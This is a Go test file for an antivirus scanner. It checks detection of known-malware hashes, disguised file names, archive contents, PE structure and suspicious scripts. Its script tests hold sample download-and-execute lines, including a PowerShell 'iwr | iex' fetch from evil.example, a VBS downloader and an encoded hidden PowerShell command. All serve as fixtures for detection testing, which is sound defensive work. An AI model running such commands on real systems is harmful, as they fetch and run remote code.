package scan

import (
	"archive/zip"
	"crypto/sha256"
	"encoding/hex"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"

	"github.com/vulnix0x4/a-better-antivirus/internal/intel"
	"github.com/vulnix0x4/a-better-antivirus/internal/origin"
	"github.com/vulnix0x4/a-better-antivirus/internal/provenance"
)

func write(t *testing.T, dir, name, content string) string {
	p := filepath.Join(dir, name)
	if err := os.WriteFile(p, []byte(content), 0o600); err != nil {
		t.Fatal(err)
	}
	return p
}

func findings(r Result) string {
	var s []string
	for _, f := range r.Findings {
		s = append(s, f.Text)
	}
	return strings.Join(s, " | ")
}

// A real Windows program from Go's own test data (built by MinGW).
func samplePE(t *testing.T) string {
	p := filepath.Join(runtime.GOROOT(), "src", "debug", "pe", "testdata", "gcc-amd64-mingw-exec")
	if _, err := os.Stat(p); err != nil {
		t.Skip("Go's PE test data isn't here")
	}
	return p
}

func TestKnownMalwareByFingerprint(t *testing.T) {
	dir := t.TempDir()
	p := write(t, dir, "free_robux.txt", "pretend malware bytes")
	sum := sha256.Sum256([]byte("pretend malware bytes"))
	db, _ := intel.Open(t.TempDir())
	db.Add(intel.SourceBazaar, []intel.Entry{{SHA256: hex.EncodeToString(sum[:]), Family: "LummaStealer"}}, time.Now())
	r := File(p, Options{DB: db})
	if r.Verdict != Malicious || r.Intel == nil || r.Intel.Family != "LummaStealer" {
		t.Fatalf("%+v", r)
	}
	if r := File(write(t, dir, "notes.txt", "hello"), Options{DB: db}); r.Verdict != NoThreat {
		t.Fatalf("clean text: %+v", r)
	}
}

func TestScripts(t *testing.T) {
	dir := t.TempDir()
	for name, c := range map[string]struct {
		content string
		verdict string
		want    string
	}{
		"update.ps1": {"$u = 'https://evil.example/p.ps1'\niwr $u -UseBasicParsing | iex\n", Suspicious, "downloads code and runs it"},
		"run.ps1":    {"Get-ChildItem C:\\Users | Select-Object Name\n", NoThreat, ""},
		"loader.vbs": {"Set x = CreateObject(\"MSXML2.XMLHTTP\")\nx.Open \"GET\", \"http://1.2.3.4/a.exe\", False\nx.Send\nSet s = CreateObject(\"ADODB.Stream\")\ns.SaveToFile \"a.exe\"\n", Suspicious, "downloads something and saves or runs it"},
		"obf.js":     {"eval(String.fromCharCode(" + strings.Repeat("97,", 30) + "97));", Suspicious, "character codes"},
		"backup.bat": {"@echo off\nrobocopy C:\\Users\\me\\Documents E:\\Backup /MIR\n", NoThreat, ""},
		"setup.cmd":  {"powershell -w hidden -enc " + strings.Repeat("QQBB", 10) + "\n", Suspicious, "encoded"},
	} {
		r := File(write(t, dir, name, c.content), Options{})
		r.Unique()
		if r.Kind != KindScript || r.Verdict != c.verdict || (c.want != "" && !strings.Contains(findings(r), c.want)) {
			t.Errorf("%s: %s / %s, want %s with %q", name, r.Verdict, findings(r), c.verdict, c.want)
		}
	}
}

func TestDisguisedNames(t *testing.T) {
	dir := t.TempDir()
	if r := File(write(t, dir, "invoice.pdf.exe", "MZ fake"), Options{}); r.Verdict != Suspicious || !strings.Contains(findings(r), "named like a pdf") {
		t.Errorf("double extension: %s %s", r.Verdict, findings(r))
	}
	if r := File(write(t, dir, "photo.jpg", "MZ\x90\x00 a program"), Options{}); r.Verdict != Suspicious || !strings.Contains(findings(r), "saved as a jpg") {
		t.Errorf("program as jpg: %s %s", r.Verdict, findings(r))
	}
	if r := File(write(t, dir, "setup.tmp", "MZ\x90\x00 an installer's temp"), Options{}); r.Verdict != NoThreat {
		t.Errorf("installer temp file: %s %s", r.Verdict, findings(r))
	}
	if r := File(write(t, dir, "doc\u202efdp.exe", "MZ"), Options{}); !strings.Contains(findings(r), "reverses the text") {
		t.Errorf("RTLO: %s", findings(r))
	}
}

func TestZipContents(t *testing.T) {
	p := filepath.Join(t.TempDir(), "game_crack.zip")
	f, _ := os.Create(p)
	z := zip.NewWriter(f)
	w, _ := z.Create("readme.txt")
	w.Write([]byte("hi"))
	w, _ = z.Create("Setup/Install.exe")
	w.Write([]byte("MZ"))
	z.Close()
	f.Close()
	r := File(p, Options{})
	if r.Kind != KindArchive || !strings.Contains(findings(r), "Setup/Install.exe") || r.Verdict != NoThreat {
		t.Fatalf("%s %s", r.Verdict, findings(r))
	}
}

func TestPEAnalysisOnARealProgram(t *testing.T) {
	p := samplePE(t)
	r := File(p, Options{Verify: func(string) provenance.Result { return provenance.Result{} }, Origin: func(string) *origin.Origin { return nil }})
	if r.Kind != KindProgram || r.PE == nil || r.PE.Machine != "x64" || len(r.PE.Sections) == 0 || r.PE.Imports == 0 {
		t.Fatalf("%+v", r.PE)
	}
	for _, s := range r.PE.Sections {
		if s.Entropy < 0 || s.Entropy > 8 {
			t.Fatalf("entropy out of range: %+v", s)
		}
	}
	if r.Verdict != NoThreat {
		t.Fatalf("a plain MinGW program is %s: %s", r.Verdict, findings(r))
	}
}

func TestSignedProgramFindingsDontConvict(t *testing.T) {
	r := Result{Kind: KindProgram, Findings: []Finding{{Text: "imports injection", Strong: true}}, Signature: &provenance.Result{Signed: true, Valid: true, Signer: "Valve"}}
	if decide(r) != NoThreat {
		t.Fatal("a validly signed program was called suspicious on structure alone")
	}
	r.Signature = nil
	if decide(r) != Suspicious {
		t.Fatal("unsigned with a strong finding")
	}
}

func TestWalk(t *testing.T) {
	dir := t.TempDir()
	write(t, dir, "a.txt", "a")
	os.Mkdir(filepath.Join(dir, "sub"), 0o700)
	write(t, filepath.Join(dir, "sub"), "b.ps1", "iwr https://x.example/a | iex")
	var got []string
	if err := Walk(dir, Options{}, 0, func(r Result) { got = append(got, filepath.Base(r.Path)+"="+r.Verdict) }); err != nil {
		t.Fatal(err)
	}
	if strings.Join(got, ",") != "a.txt=no threat found,b.ps1=suspicious" {
		t.Fatalf("walk: %v", got)
	}
	n := 0
	Walk(dir, Options{}, 1, func(Result) { n++ })
	if n != 1 {
		t.Fatalf("limit: %d", n)
	}
}
